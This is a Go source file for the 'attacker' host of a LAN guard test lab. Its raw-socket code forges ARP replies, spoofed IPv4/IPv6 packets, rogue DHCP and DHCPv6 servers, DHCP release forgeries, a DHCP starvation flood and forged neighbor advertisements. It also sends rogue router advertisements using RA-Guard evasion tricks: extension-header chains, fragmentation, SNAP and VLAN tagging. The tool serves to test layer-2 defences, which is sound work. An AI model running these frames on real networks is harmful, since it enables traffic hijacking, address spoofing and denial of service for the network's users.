//go:build linux

// attack plays the misbehaving host of the LAN guard lab: it sends one kind of forged
// frame, or listens for the frames that got through.
//
//	attack listen IF SECONDS            print the marker of every test frame received
//	attack send IF KIND SRC-MAC [ARGS]  see kinds below; every frame carries "LG:<marker>;"
//	attack dhcpd IF SECONDS IP          a rogue DHCP server that offers IP to everybody
//	attack flood IF COUNT               DHCPDISCOVERs from random hardware addresses
//
// Kinds (the marker is the first argument):
//
//	arp MARKER SENDER-MAC SENDER-IP TARGET-IP    ARP reply
//	ip MARKER SRC-IP DST-IP                      UDP packet
//	ip6 MARKER SRC-IP DST-IP                     UDP packet
//	dhcp-offer MARKER CLIENT-MAC IP              DHCP server message
//	dhcp-release MARKER CLIENT-MAC IP            DHCPRELEASE
//	dhcp6-advertise MARKER                       DHCPv6 server message
//	ra MARKER HOW                                router advertisement; HOW: plain, hopopts,
//	                                             dstopts, chain, frag, atomic, snap, vlan0, vlan, qinq
//	na MARKER TARGET                             neighbor advertisement
package main

import (
	"bytes"
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"net"
	"net/netip"
	"os"
	"strconv"
	"syscall"
	"time"
)

func die(a ...any) { fmt.Fprintln(os.Stderr, a...); os.Exit(1) }

func htons(v uint16) uint16 { return v<<8 | v>>8 }

type link struct {
	fd  int
	idx int
	mac net.HardwareAddr
}

func open(name string) *link {
	i, err := net.InterfaceByName(name)
	if err != nil {
		die(err)
	}
	fd, err := syscall.Socket(syscall.AF_PACKET, syscall.SOCK_RAW, int(htons(syscall.ETH_P_ALL)))
	if err != nil {
		die(err)
	}
	if err := syscall.Bind(fd, &syscall.SockaddrLinklayer{Protocol: htons(syscall.ETH_P_ALL), Ifindex: i.Index}); err != nil {
		die(err)
	}
	return &link{fd, i.Index, i.HardwareAddr}
}

func (l *link) send(f []byte) {
	for len(f) < 60 {
		f = append(f, 0)
	}
	if err := syscall.Sendto(l.fd, f, 0, &syscall.SockaddrLinklayer{Ifindex: l.idx}); err != nil {
		die("send:", err)
	}
}

// recv calls fn with every received frame until the time is up.
func (l *link) recv(d time.Duration, fn func(f []byte)) {
	end := time.Now().Add(d)
	buf := make([]byte, 65536)
	for time.Now().Before(end) {
		tv := syscall.Timeval{Usec: 200000}
		_ = syscall.SetsockoptTimeval(l.fd, syscall.SOL_SOCKET, syscall.SO_RCVTIMEO, &tv)
		n, from, err := syscall.Recvfrom(l.fd, buf, 0)
		if err != nil {
			continue
		}
		if ll, ok := from.(*syscall.SockaddrLinklayer); ok && ll.Pkttype == syscall.PACKET_OUTGOING {
			continue
		}
		fn(buf[:n])
	}
}

func mac(s string) net.HardwareAddr {
	m, err := net.ParseMAC(s)
	if err != nil {
		die(err)
	}
	return m
}

var bcast = net.HardwareAddr{255, 255, 255, 255, 255, 255}
var mcast6 = net.HardwareAddr{0x33, 0x33, 0, 0, 0, 1}

func eth(dst, src net.HardwareAddr, typ uint16, body []byte) []byte {
	b := append(append([]byte{}, dst...), src...)
	return append(binary.BigEndian.AppendUint16(b, typ), body...)
}

func sum(b []byte, s uint32) uint16 {
	for i := 0; i+1 < len(b); i += 2 {
		s += uint32(b[i])<<8 | uint32(b[i+1])
	}
	if len(b)%2 == 1 {
		s += uint32(b[len(b)-1]) << 8
	}
	for s>>16 != 0 {
		s = s&0xffff + s>>16
	}
	return ^uint16(s)
}

func ip4(src, dst string, sport, dport uint16, body []byte) []byte {
	b := make([]byte, 28, 28+len(body))
	b[0], b[8], b[9] = 0x45, 64, 17
	binary.BigEndian.PutUint16(b[2:], uint16(28+len(body)))
	s, d := netip.MustParseAddr(src).As4(), netip.MustParseAddr(dst).As4()
	copy(b[12:], s[:])
	copy(b[16:], d[:])
	binary.BigEndian.PutUint16(b[10:], sum(b[:20], 0))
	binary.BigEndian.PutUint16(b[20:], sport)
	binary.BigEndian.PutUint16(b[22:], dport)
	binary.BigEndian.PutUint16(b[24:], uint16(8+len(body)))
	return append(b, body...)
}

// l4sum fills the checksum of an ICMPv6 (at 2) or UDP (at 6) message over IPv6.
func l4sum(src, dst string, proto byte, m []byte, at int) []byte {
	s, d := netip.MustParseAddr(src).As16(), netip.MustParseAddr(dst).As16()
	p := append(append([]byte{}, s[:]...), d[:]...)
	p = binary.BigEndian.AppendUint32(p, uint32(len(m)))
	p = append(append(p, 0, 0, 0, proto), m...)
	binary.BigEndian.PutUint16(m[at:], sum(p, 0))
	return m
}

func ip6(src, dst string, nh byte, body []byte) []byte {
	s, d := netip.MustParseAddr(src).As16(), netip.MustParseAddr(dst).As16()
	b := []byte{0x60, 0, 0, 0, byte(len(body) >> 8), byte(len(body)), nh, 255}
	return append(append(append(b, s[:]...), d[:]...), body...)
}

func udp(sport, dport uint16, body []byte) []byte {
	b := binary.BigEndian.AppendUint16(nil, sport)
	b = binary.BigEndian.AppendUint16(b, dport)
	b = binary.BigEndian.AppendUint16(b, uint16(8+len(body)))
	return append(append(b, 0, 0), body...)
}

func dhcp(op, typ byte, client net.HardwareAddr, xid uint32, ciaddr, yiaddr, server, marker string) []byte {
	b := make([]byte, 240)
	b[0], b[1], b[2] = op, 1, 6
	binary.BigEndian.PutUint32(b[4:], xid)
	put := func(at int, a string) {
		if a != "" {
			x := netip.MustParseAddr(a).As4()
			copy(b[at:], x[:])
		}
	}
	put(12, ciaddr)
	put(16, yiaddr)
	put(20, server)
	copy(b[28:], client)
	copy(b[236:], []byte{99, 130, 83, 99})
	b = append(b, 53, 1, typ)
	if op == 2 {
		s := netip.MustParseAddr(server).As4()
		b = append(append(b, 54, 4), s[:]...)
		b = append(b, 51, 4, 0, 0, 14, 16, 1, 4, 255, 255, 255, 0)
		b = append(append(b, 3, 4), s[:]...)
	}
	m := "LG:" + marker + ";"
	b = append(append(b, 224, byte(len(m))), m...)
	return append(b, 255)
}

func main() {
	if len(os.Args) < 4 {
		die("usage: see the source")
	}
	cmd, l, a := os.Args[1], open(os.Args[2]), os.Args[3:]
	secs := func() time.Duration { n, _ := strconv.Atoi(a[0]); return time.Duration(n) * time.Second }
	switch cmd {
	case "listen":
		l.recv(secs(), func(f []byte) {
			if i := bytes.Index(f, []byte("LG:")); i >= 0 {
				if j := bytes.IndexByte(f[i:], ';'); j > 0 {
					fmt.Println(string(f[i+3 : i+j]))
				}
			}
		})
	case "dhcpd":
		l.recv(secs(), func(f []byte) {
			if len(f) < 14+28+243 || f[12] != 8 || f[13] != 0 || f[23] != 17 || binary.BigEndian.Uint16(f[36:]) != 67 || f[42] != 1 {
				return
			}
			b := f[42:]
			typ := byte(2)
			if i := bytes.Index(b[236:], []byte{53, 1, 3}); i >= 0 {
				typ = 5
			}
			c := net.HardwareAddr(b[28:34])
			r := dhcp(2, typ, append(net.HardwareAddr{}, c...), binary.BigEndian.Uint32(b[4:]), "", a[1], "10.10.0.66", "rogue-dhcpd")
			l.send(eth(bcast, l.mac, 0x0800, ip4("10.10.0.66", "255.255.255.255", 67, 68, r)))
		})
	case "flood":
		n, _ := strconv.Atoi(a[0])
		for range n {
			r := make([]byte, 9)
			_, _ = rand.Read(r)
			m := append(net.HardwareAddr{2}, r[:5]...)
			l.send(eth(bcast, m, 0x0800, ip4("0.0.0.0", "255.255.255.255", 68, 67, dhcp(1, 1, m, binary.BigEndian.Uint32(r[5:]), "", "", "", "flood"))))
		}
	case "send":
		if len(a) < 3 {
			die("send IF KIND SRC-MAC MARKER ...")
		}
		send(l, a[0], mac(a[1]), a[2], append(a[3:], "", "", ""))
	default:
		die("unknown command", cmd)
	}
}

func send(l *link, kind string, src net.HardwareAddr, marker string, a []string) {
	mark := []byte("LG:" + marker + ";")
	switch kind {
	case "arp":
		s, t := netip.MustParseAddr(a[1]).As4(), netip.MustParseAddr(a[2]).As4()
		b := append([]byte{0, 1, 8, 0, 6, 4, 0, 2}, mac(a[0])...)
		b = append(append(append(append(b, s[:]...), bcast...), t[:]...), mark...)
		l.send(eth(bcast, src, 0x0806, b))
	case "ip":
		l.send(eth(bcast, src, 0x0800, ip4(a[0], a[1], 9999, 9999, mark)))
	case "ip6":
		l.send(eth(mcast6, src, 0x86dd, ip6(a[0], a[1], 17, l4sum(a[0], a[1], 17, udp(9999, 9999, mark), 6))))
	case "dhcp-offer":
		l.send(eth(bcast, src, 0x0800, ip4("10.10.0.66", "255.255.255.255", 67, 68, dhcp(2, 2, mac(a[0]), 7, "", a[1], "10.10.0.66", marker))))
	case "dhcp-release":
		l.send(eth(bcast, src, 0x0800, ip4(a[1], "10.10.0.1", 68, 67, dhcp(1, 7, mac(a[0]), 7, a[1], "", "", marker))))
	case "dhcp6-advertise":
		m := append([]byte{2, 0, 0, 7, 0, 224, byte(0), byte(len(mark))}, mark...)
		l.send(eth(mcast6, src, 0x86dd, ip6("fe80::66", "ff02::1", 17, l4sum("fe80::66", "ff02::1", 17, udp(547, 546, m), 6))))
	case "na":
		t := netip.MustParseAddr(a[0]).As16()
		m := append(append([]byte{136, 0, 0, 0, 0x20, 0, 0, 0}, t[:]...), 2, 1)
		m = opt(append(m, src...), mark)
		l.send(eth(mcast6, src, 0x86dd, ip6(a[0], "ff02::1", 58, l4sum(a[0], "ff02::1", 58, m, 2))))
	case "ra":
		ra(l, src, a[0], mark)
	default:
		die("unknown kind", kind)
	}
}

// opt adds the marker as an ND option nobody knows.
func opt(m, mark []byte) []byte {
	n := (2 + len(mark) + 7) / 8
	o := make([]byte, n*8)
	o[0], o[1] = 253, byte(n)
	copy(o[2:], mark)
	return append(m, o...)
}

func ra(l *link, src net.HardwareAddr, how string, mark []byte) {
	const from, to = "fe80::66", "ff02::1"
	var first []byte
	m := []byte{134, 0, 0, 0, 64, 0, 7, 8, 0, 0, 0, 0, 0, 0, 0, 0}
	p := netip.MustParseAddr("2001:db8:bad::").As16()
	if how == "frag" { // the first fragment carries the marker: without it the rest is useless
		first, mark = mark, []byte("-")
	}
	m = append(m, 3, 4, 64, 0xc0, 0, 0, 14, 16, 0, 0, 14, 16, 0, 0, 0, 0)
	m = l4sum(from, to, 58, opt(append(m, p[:]...), mark), 2)
	ext := func(nh byte) []byte { return []byte{nh, 0, 1, 4, 0, 0, 0, 0} }
	out := func(typ uint16, b []byte) { l.send(eth(mcast6, src, typ, b)) }
	switch how {
	case "plain":
		out(0x86dd, ip6(from, to, 58, m))
	case "hopopts":
		out(0x86dd, ip6(from, to, 0, append(ext(58), m...)))
	case "dstopts":
		out(0x86dd, ip6(from, to, 60, append(ext(58), m...)))
	case "chain": // more headers than any packet needs
		var b []byte
		for range 11 {
			b = append(b, ext(60)...)
		}
		out(0x86dd, ip6(from, to, 60, append(append(b, ext(58)...), m...)))
	case "atomic":
		out(0x86dd, ip6(from, to, 44, append([]byte{58, 0, 0, 0, 0, 0, 0, 9}, m...)))
	case "frag": // the advertisement starts in the second fragment (RFC 7113)
		all := append(append([]byte{58, 14, 1, 116}, make([]byte, 116)...), m...)
		copy(all[4:], first)
		out(0x86dd, ip6(from, to, 44, append([]byte{60, 0, 0, 1, 0, 0, 0, 8}, all[:64]...)))
		out(0x86dd, ip6(from, to, 44, append([]byte{60, 0, 0, 64, 0, 0, 0, 8}, all[64:]...)))
	case "snap":
		b := append([]byte{0xaa, 0xaa, 3, 0, 0, 0, 0x86, 0xdd}, ip6(from, to, 58, m)...)
		out(uint16(len(b)), b)
	case "vlan0", "vlan":
		id := byte(0)
		if how == "vlan" { // the port's own VLAN, tagged
			id = 10
		}
		out(0x8100, append([]byte{0, id, 0x86, 0xdd}, ip6(from, to, 58, m)...))
	case "qinq": // a priority tag in front of another one
		out(0x8100, append([]byte{0, 0, 0x81, 0, 0, 0, 0x86, 0xdd}, ip6(from, to, 58, m)...))
	default:
		die("unknown way", how)
	}
}
